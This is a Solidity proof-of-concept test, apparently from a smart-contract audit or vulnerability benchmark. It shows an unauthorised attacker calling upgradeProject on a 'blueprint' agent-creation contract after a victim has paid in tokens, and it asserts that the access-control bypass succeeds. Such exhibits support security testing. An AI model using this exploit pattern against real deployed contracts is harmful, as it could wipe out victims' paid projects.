// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_490_L03_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // Admin configures payment token and cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds and approves the protocol
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Victim creates an agent paying with tokens, setting requestDeploymentID
        vm.prank(VICTIM);
        blueprint.createAgentWithToken(
            projectId, "base64Proposal", address(0), "serverURL", address(mockToken)
        );

        // Unauthorized attacker resets the project via upgradeProject
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", projectId);
        bool ok = _bypass("unauthorizedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: upgradeProject should have reverted for non-owner");
    }
}
